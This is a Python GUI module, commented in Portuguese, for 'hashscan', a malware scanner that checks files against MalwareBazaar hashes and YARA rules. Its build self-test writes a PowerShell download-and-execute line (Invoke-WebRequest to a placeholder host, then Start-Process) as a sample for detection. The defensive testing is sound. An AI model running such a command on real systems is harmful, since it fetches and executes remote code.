"""Janela do agente (tkinter, que já vem com o Python)."""

import queue
import sys
import threading
import time
import tkinter as tk
import webbrowser
from pathlib import Path
from tkinter import filedialog, messagebox, ttk

from .. import __version__
from ..parallel import MODE_LABELS, MODES, mode_settings
from .. import allowlist
from ..credentials import delete_key, load_key, save_key
from ..feeds import TooSoon
from . import core

SEV_ORDER = {"high": 0, "medium": 1, "low": 2, "info": 3}


class KeyDialog(tk.Toplevel):
    """Pede a Auth-Key do abuse.ch."""

    def __init__(self, parent, first_run: bool):
        super().__init__(parent)
        self.title("Chave do abuse.ch")
        self.resizable(False, False)
        self.transient(parent)
        self.result: str | None = None
        pad = {"padx": 14, "pady": 6}

        intro = ("Para comparar seus arquivos com a lista de malwares do MalwareBazaar, "
                 "o hashscan precisa de uma Auth-Key gratuita do abuse.ch.\n\n"
                 "A chave fica salva só neste computador, criptografada pelo Windows.")
        if first_run:
            intro += "\nVocê pode pular e usar só as regras YARA por enquanto."
        ttk.Label(self, text=intro, wraplength=420, justify="left").pack(anchor="w", **pad)
        ttk.Button(self, text="Criar minha chave grátis (auth.abuse.ch)",
                   command=lambda: webbrowser.open("https://auth.abuse.ch/")).pack(anchor="w", **pad)

        self.var = tk.StringVar()
        self.entry = ttk.Entry(self, textvariable=self.var, show="•", width=56)
        self.entry.pack(anchor="w", **pad)
        self.show = tk.BooleanVar()
        ttk.Checkbutton(self, text="Mostrar", variable=self.show,
                        command=lambda: self.entry.config(show="" if self.show.get() else "•")
                        ).pack(anchor="w", padx=14)

        row = ttk.Frame(self)
        row.pack(fill="x", padx=14, pady=12)
        ttk.Button(row, text="Salvar", command=self._ok).pack(side="right")
        ttk.Button(row, text="Agora não", command=self.destroy).pack(side="right", padx=6)
        self.bind("<Return>", lambda e: self._ok())
        self.entry.focus_set()
        self.grab_set()

    def _ok(self):
        key = self.var.get().strip()
        if not key:
            messagebox.showwarning("Chave vazia", "Cole a chave ou clique em 'Agora não'.", parent=self)
            return
        self.result = key
        self.destroy()


class AgentApp:
    def __init__(self, root: tk.Tk):
        self.root = root
        self.cfg = core.load_config()
        self.events: queue.Queue = queue.Queue()
        self.busy = False
        self.last_link: str | None = None
        self.closing = False
        self.scan_started: float | None = None
        self.last_report_path: Path | None = None

        root.title(f"hashscan · agente {__version__}")
        root.geometry("820x560")
        root.minsize(640, 420)

        top = ttk.Frame(root, padding=12)
        top.pack(fill="x")
        ttk.Label(top, text="Pasta:").pack(side="left")
        self.folder = tk.StringVar(value=self.cfg.get("last_folder", ""))
        ttk.Entry(top, textvariable=self.folder).pack(side="left", fill="x", expand=True, padx=6)
        ttk.Button(top, text="Escolher…", command=self.choose).pack(side="left")

        bar = ttk.Frame(root, padding=(12, 0))
        bar.pack(fill="x")
        self.btn_scan = ttk.Button(bar, text="Escanear", command=self.start_scan)
        self.btn_scan.pack(side="left")
        self.btn_db = ttk.Button(bar, text="Atualizar base", command=self.start_update)
        self.btn_db.pack(side="left", padx=6)
        self.btn_panel = ttk.Button(bar, text="Abrir no painel", command=self.open_panel,
                                    state="disabled")
        self.btn_panel.pack(side="left")
        self.btn_stop = ttk.Button(bar, text="Parar", command=self.stop_scan, state="disabled")
        self.btn_stop.pack(side="left", padx=6)
        ttk.Button(bar, text="Chave abuse.ch…", command=self.change_key).pack(side="right")
        ttk.Button(bar, text="Importar confiáveis…", command=self.import_trusted).pack(side="right", padx=6)

        modes = ttk.Frame(root, padding=(12, 8, 12, 0))
        modes.pack(fill="x")
        ttk.Label(modes, text="Intensidade:").pack(side="left")
        self.mode = tk.StringVar(value=self.cfg.get("mode", "suave"))
        for m in MODES:
            ttk.Radiobutton(modes, text=MODE_LABELS[m], value=m, variable=self.mode,
                            command=self._save_opts).pack(side="left", padx=(8, 0))
        self.mode_hint = tk.StringVar()
        ttk.Label(modes, textvariable=self.mode_hint, foreground="#666").pack(side="left", padx=12)
        self._update_mode_hint()
        self.stop_event = threading.Event()

        opts = ttk.Frame(root, padding=(12, 6))
        opts.pack(fill="x")
        self.open_after = tk.BooleanVar(value=self.cfg.get("open_panel", True))
        ttk.Checkbutton(opts, text="Abrir o painel ao terminar", variable=self.open_after,
                        command=self._save_opts).pack(side="left")
        self.mask = tk.BooleanVar(value=self.cfg.get("mask_paths", True))
        ttk.Checkbutton(opts, text="Esconder o nome de usuário nos caminhos", variable=self.mask,
                        command=self._save_opts).pack(side="left", padx=12)

        self.status = tk.StringVar()
        ttk.Label(root, textvariable=self.status, padding=(12, 0)).pack(anchor="w")
        self.progress = ttk.Progressbar(root, mode="indeterminate")
        self.progress.pack(fill="x", padx=12, pady=6)

        # Linhas longas quebram dentro da janela (caminhos sem espaço quebram no
        # meio, se preciso) e a barra vertical aparece quando o log cresce.
        log_frame = ttk.Frame(root)
        log_frame.pack(fill="both", expand=True, padx=12, pady=(0, 12))
        self.log = tk.Text(log_frame, height=18, wrap="word", font=("Consolas", 10))
        scroll = ttk.Scrollbar(log_frame, orient="vertical", command=self.log.yview)
        self.log.configure(yscrollcommand=scroll.set)
        scroll.pack(side="right", fill="y")
        self.log.pack(side="left", fill="both", expand=True)
        self.log.tag_config("high", foreground="#c62828")
        self.log.tag_config("medium", foreground="#e67e00")
        self.log.tag_config("low", foreground="#2e7d32")
        self.log.tag_config("info", foreground="#1565c0")
        self.log.tag_config("dim", foreground="#777777")
        self.log.config(state="disabled")

        self.refresh_status()
        self.write("Pronto. Escolha uma pasta e clique em Escanear.\n", "dim")
        root.protocol("WM_DELETE_WINDOW", self.on_close)
        root.after(100, self._poll)
        if load_key() is None:
            root.after(300, lambda: self.change_key(first_run=True))

    # --- utilidades ----------------------------------------------------------
    def write(self, text: str, tag: str | None = None):
        self.log.config(state="normal")
        self.log.insert("end", text, tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def refresh_status(self):
        count, updated = core.db_status()
        base = (f"Base: {count:,} hashes (atualizada em {updated[:16].replace('T', ' ')} UTC)"
                .replace(",", ".") if count else "Base: vazia (só regras YARA)")
        key = "chave salva" if load_key() else "sem chave"
        n = len(allowlist.load())
        trusted = f" · {n} confiáve{'is' if n != 1 else 'l'}" if n else ""
        self.status.set(f"{base} · abuse.ch: {key}{trusted}")

    def _update_mode_hint(self):
        m = self.mode.get()
        workers, _ = mode_settings(m)
        hints = {"suave": "1 processo em segundo plano; o PC continua leve",
                 "equilibrado": f"{workers} processos, prioridade abaixo do normal",
                 "rapido": f"{workers} processos, prioridade normal; pode deixar o PC lento"}
        self.mode_hint.set(hints[m])

    def _save_opts(self):
        self.cfg["mode"] = self.mode.get()
        self._update_mode_hint()
        self.cfg["open_panel"] = self.open_after.get()
        self.cfg["mask_paths"] = self.mask.get()
        core.save_config(self.cfg)

    def set_busy(self, busy: bool):
        self.busy = busy
        state = "disabled" if busy else "normal"
        self.btn_scan.config(state=state)
        self.btn_db.config(state=state)
        self.btn_stop.config(state="normal" if busy else "disabled")
        self.progress.stop()
        self.progress.config(mode="indeterminate", value=0)
        if busy:
            self.progress.start(12)

    def run_in_thread(self, func, *args):
        def target():
            try:
                self.events.put(("done", func(*args)))
            except Exception as e:  # mostra o erro na janela, não derruba o app
                self.events.put(("error", e))
        self.set_busy(True)
        threading.Thread(target=target, daemon=True).start()

    def _poll(self):
        try:
            while True:
                kind, value = self.events.get_nowait()
                if kind == "file":
                    self.status.set(value)
                elif kind == "progress":
                    self.show_progress(value)
                elif kind == "done":
                    self.set_busy(False)
                    if self.closing:
                        self.root.destroy()
                        return
                    value()
                elif kind == "error":
                    self.set_busy(False)
                    if self.closing:
                        self.root.destroy()
                        return
                    self.refresh_status()
                    self.write(f"\nErro: {value}\n", "high")
                    messagebox.showerror("hashscan", str(value))
        except queue.Empty:
            pass
        self.root.after(100, self._poll)

    # --- ações ---------------------------------------------------------------
    def show_progress(self, st: dict):
        if self.scan_started is None:
            return
        self.status.set(core.progress_text(st, time.monotonic() - self.scan_started))
        if st["listing_done"] and st["listed_bytes"]:
            # Já sabemos o total: a barra passa a mostrar o quanto falta.
            if str(self.progress.cget("mode")) != "determinate":
                self.progress.stop()
                self.progress.config(mode="determinate", maximum=100)
            self.progress["value"] = 100 * st["done_bytes"] / st["listed_bytes"]

    def on_close(self):
        if not self.busy:
            self.root.destroy()
            return
        if messagebox.askyesno("hashscan", "Há um scan em andamento.\n"
                               "Parar, salvar o resultado parcial e fechar?"):
            self.closing = True
            self.stop_event.set()
            self.status.set("Encerrando…")

    def choose(self):
        folder = filedialog.askdirectory(initialdir=self.folder.get() or str(Path.home()))
        if folder:
            self.folder.set(folder)

    def change_key(self, first_run: bool = False):
        dlg = KeyDialog(self.root, first_run)
        self.root.wait_window(dlg)
        if dlg.result:
            save_key(dlg.result)
            self.refresh_status()
            if messagebox.askyesno("hashscan", "Chave salva. Baixar a lista de hashes agora?"):
                self.start_update()
        elif not first_run and load_key() and messagebox.askyesno(
                "hashscan", "Apagar a chave salva neste computador?"):
            delete_key()
            self.refresh_status()

    def import_trusted(self):
        path = filedialog.askopenfilename(
            title="Lista de confiáveis exportada pelo painel",
            filetypes=[("Lista do hashscan", "*.json"), ("Todos os arquivos", "*.*")],
            initialdir=str(Path.home() / "Downloads"))
        if not path:
            return
        try:
            new, total = allowlist.import_file(Path(path))
        except (OSError, ValueError) as e:
            messagebox.showerror("hashscan", f"Não consegui importar: {e}")
            return
        self.refresh_status()
        self.write(f"\n{new} confiável(is) novo(s); lista com {total}. "
                   "Eles não geram mais alerta de YARA nem de heurística "
                   "(hash conhecido de malware continua alertando).\n", "dim")

    def start_update(self):
        key = load_key()
        if not key:
            self.change_key()
            return
        self.write("\nBaixando a lista do MalwareBazaar (últimas 48h)…\n", "dim")

        def work():
            try:
                new, total = core.update_db(key, "recent")
            except TooSoon as e:
                msg = str(e)  # 'e' deixa de existir quando o except termina
                return lambda: self.write(f"{msg}\n", "medium")

            def finish():
                self.write(f"{new} hash(es) novo(s). Base com {total} hash(es).\n")
                self.refresh_status()
            return finish
        self.run_in_thread(work)

    def start_scan(self):
        folder = Path(self.folder.get().strip())
        if not folder.exists():
            messagebox.showwarning("hashscan", f"A pasta não existe:\n{folder}")
            return
        self.cfg["last_folder"] = str(folder)
        core.save_config(self.cfg)
        self.btn_panel.config(state="disabled")
        mode = self.mode.get()
        self.write(f"\nEscaneando {folder} (modo {MODE_LABELS[mode].lower()})…\n", "dim")
        self.stop_event.clear()
        self.scan_started = time.monotonic()

        def work():
            report, elapsed = core.run_scan(
                folder, None, mode, self.stop_event,
                on_progress=lambda st: self.events.put(("progress", st)))
            path = core.save_report(report, elapsed)
            link = core.panel_link(report, elapsed, self.cfg)
            return lambda: self.scan_finished(report, elapsed, path, link)
        self.run_in_thread(work)

    def stop_scan(self):
        self.stop_event.set()
        self.btn_stop.config(state="disabled")
        self.write("Parando… (terminando os arquivos que já estavam em análise)\n", "dim")

    def scan_finished(self, report, elapsed, path, link):
        self.refresh_status()
        if report.cancelled:
            self.write("Scan interrompido: o resultado abaixo é parcial.\n", "medium")
        flagged = sorted(report.flagged, key=lambda f: min(
            SEV_ORDER.get(x.get("severity"), 9) for x in f.findings))
        for f in flagged:
            for x in f.findings:
                sev = x.get("severity", "?")
                self.write(f"[!] {sev.upper():<6} ", sev)
                self.write(f"{f.path}\n         {x['detail']}\n")
        s = report.to_dict()["summary"]
        if s.get("trusted"):
            self.write(f"{s['trusted']} arquivo(s) na lista de confiáveis não geraram alerta.\n", "dim")
        mins, secs = divmod(int(elapsed), 60)
        self.write(f"\n{s['scanned']} arquivo(s) em {mins:02d}:{secs:02d}, {s['skipped']} ignorado(s), "
                   f"{s['flagged']} suspeito(s).\n")
        for reason, n in sorted(core.skipped_summary(report).items(), key=lambda kv: -kv[1]):
            self.write(f"  ignorados — {reason}: {n}\n", "dim")
        self.write(f"Relatório salvo em {path}\n")
        self.scan_started = None
        self.last_link, self.last_report_path = link, path
        self.btn_panel.config(state="normal")
        if self.open_after.get():
            self.open_panel()

    def open_panel(self):
        if self.last_link is None and self.last_report_path:
            messagebox.showinfo(
                "hashscan",
                "O resultado é grande demais para abrir direto.\n"
                f"No painel, arraste o arquivo:\n{self.last_report_path}")
        core.open_panel(self.last_link, self.cfg)


def selftest() -> int:
    """Usado no build: confere se regras e scan funcionam dentro do .exe."""
    import tempfile
    from ..yara_engine import YaraEngine
    engine = YaraEngine()
    with tempfile.TemporaryDirectory() as tmp:
        f = Path(tmp) / "x.ps1"
        f.write_text("Invoke-WebRequest https://exemplo.invalid/a -OutFile a.exe\nStart-Process a.exe")
        ok = any(x["rule"].endswith("Script_Download_And_Execute") for x in engine.scan_file(f))
        from ..parallel import scan_parallel
        report = scan_parallel(Path(tmp), workers=2, priority="low")
        ok = ok and len(report.flagged) == 1
    return 0 if ok and len(engine.list_rules()) >= 4 else 1


def main() -> None:
    import multiprocessing
    multiprocessing.freeze_support()  # obrigatório no .exe para os processos do scan
    if "--selftest" in sys.argv:
        sys.exit(selftest())
    root = tk.Tk()
    try:
        ttk.Style(root).theme_use("vista")
    except tk.TclError:
        pass
    AgentApp(root)
    root.mainloop()


if __name__ == "__main__":
    main()
